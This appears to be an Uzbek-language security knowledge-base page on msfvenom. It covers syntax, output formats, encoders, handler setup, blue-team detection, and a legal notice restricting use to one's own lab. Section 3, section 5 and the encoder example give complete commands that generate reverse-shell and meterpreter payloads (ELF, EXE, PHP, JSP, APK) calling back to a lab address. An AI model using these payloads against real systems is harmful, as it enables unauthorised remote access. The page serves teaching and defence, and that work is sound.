# Senior · msfvenom — payload generatsiya va himoya

> **Qisqacha:** msfvenom — Metasploit’ning payload/shellcode generatori. Turli format (exe, elf, apk, php, raw) va platform uchun payload yasaydi. Bu yerda: sintaksis, formatlar, encoder’lar (va nega ular AV’ni aldamaydi), handler, va blue team detection. Faqat o‘z lab’ingizda test VM’da.
>
> To‘liq tafsilot pastda. Qonuniy eslatma tagida.

---

## 1. msfvenom nima
`msfpayload` + `msfencode` birlashmasi. Bir buyruq bilan payload yasaydi.

## 2. Sintaksis
```bash
msfvenom -p <payload> LHOST=<ip> LPORT=<port> -f <format> -o <fayl>
```
| Flag | Ma'no |
|---|---|
| `-p` | Payload |
| `-f` | Chiqish formati (exe, elf, raw, php...) |
| `-o` | Chiqish fayli |
| `-e` | Encoder |
| `-i` | Encoder takrori |
| `-a` | Arxitektura (x86/x64) |
| `--platform` | Platforma |
| `-b` | "Bad chars" (chetlab o‘tish) |
| `-l payloads` | Ro‘yxat |

## 3. Keng tarqalgan payloadlar (lab test uchun)

### Linux
```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f elf -o shell.elf
```
### Windows
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f exe -o test.exe
```
### Web
```bash
msfvenom -p php/meterpreter_reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f raw -o shell.php
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f raw -o shell.jsp
```
### Android (o‘z test qurilmangiz)
```bash
msfvenom -p android/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -o test.apk
```
### Shellcode (exploit dev uchun)
```bash
msfvenom -p linux/x64/exec CMD=/bin/sh -f c    # C massiv
```

## 4. Formatlar
`exe, exe-service, elf, macho, apk, php, asp, jsp, war, py, raw, c, dll, psh (powershell)`.

Ro‘yxat: `msfvenom --list formats`

## 5. Handler (payload’ni qabul qilish)
```bash
msfconsole -q
use exploit/multi/handler
set PAYLOAD linux/x64/shell_reverse_tcp   # payload bilan BIR XIL
set LHOST 10.0.0.1
set LPORT 4444
run
```

## 6. Encoder’lar haqida HAQIQAT

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=.. -e x64/xor_dynamic -i 10 -f exe -o enc.exe
```
⚠️ **Muhim haqiqat:** encoder’lar (shikata_ga_nai va b.) **AV’ni aldash uchun EMAS** — ular dastlab "bad char"larni olib tashlash uchun yaratilgan. Zamonaviy AV/EDR ularni osongina ushlaydi (signaturalari ma'lum). "msfvenom + encoder = AV bypass" — eskirgan, ishlamaydigan afsona.

Bu knowledge base’da **AV/EDR chetlab o‘tish texnikalari yozilmaydi** — bu operatsion hujum uplifti. msfvenom bu yerda payload **tushunchasini** o‘rganish va o‘z test VM’ingizda handler bilan ishlashni ko‘rsatish uchun. Haqiqiy qizil jamoa engagement’da bu ishni litsenziyali vositalar va yozma ruxsat bilan professional bajaradi.

## 7. 🛡️ BLUE TEAM — msfvenom payloadlarini aniqlash
- **AV/EDR** — deyarli barcha standart msfvenom payload imzosi ma'lum, darhol ushlanadi.
- **YARA qoidalari** — meterpreter stub, msf shellcode naqshlari.
- **Statik tahlil** — `strings`, entropy (yuqori entropy = shifrlangan/packed).
- **Behavioral** — yangi exe tarmoqqa ulansa, jarayon in'ektsiya qilsa.
- **Network** — handler’ga ulanish (reverse_tcp) IDS’da ko‘rinadi.

```bash
# Blue team: shubhali faylni tekshirish
strings suspicious.exe | grep -i "meterpreter\|metsrv"
yara meterpreter.yar suspicious.exe
# VirusTotal (lab namunasi, maxfiy emas)
```

### Himoya
- Zamonaviy EDR (Defender, CrowdStrike...)
- Application allowlisting (AppLocker/WDAC) — noma'lum exe ishlamaydi
- Email/web filtering (payload yetib kelmasin)
- Egress filtering (handler’ga chiqib bo‘lmasin)
- Foydalanuvchi ta'limi (ishonchsiz faylni ochmaslik)

## 8. Amaliy (o‘z test VM’ingizda)
1. Linux reverse shell elf yasang, o‘z Metasploitable’ingizda ishga tushiring, handler bilan ushlang.
2. **Blue team:** o‘sha faylni `strings`/YARA bilan tahlil qiling — qanday belgilar bor?
3. Defender yoqilgan test Windows VM’da standart payload darhol ushlanishini ko‘ring (nega EDR muhim).

---

---

## ⚖️ Qonuniy eslatma

Bu sahifadagi tool va texnikalar **faqat o‘zingizga tegishli yoki egasidan yozma ruxsat (Rules of Engagement) olingan** tizimlarda qo‘llanadi. Ruxsatsiz skanerlash, parol sinash, kirish yoki ma’lumot o‘g‘irlash — O‘zbekiston Jinoyat Kodeksi (272–278-moddalar) va xalqaro qonunlar bo‘yicha **jinoiy javobgarlik**. Professional pentest doim **scope hujjati + yozma ruxsat** bilan boshlanadi. Mashq uchun: o‘z VM laboratoriyangiz, TryHackMe, Hack The Box, VulnHub.
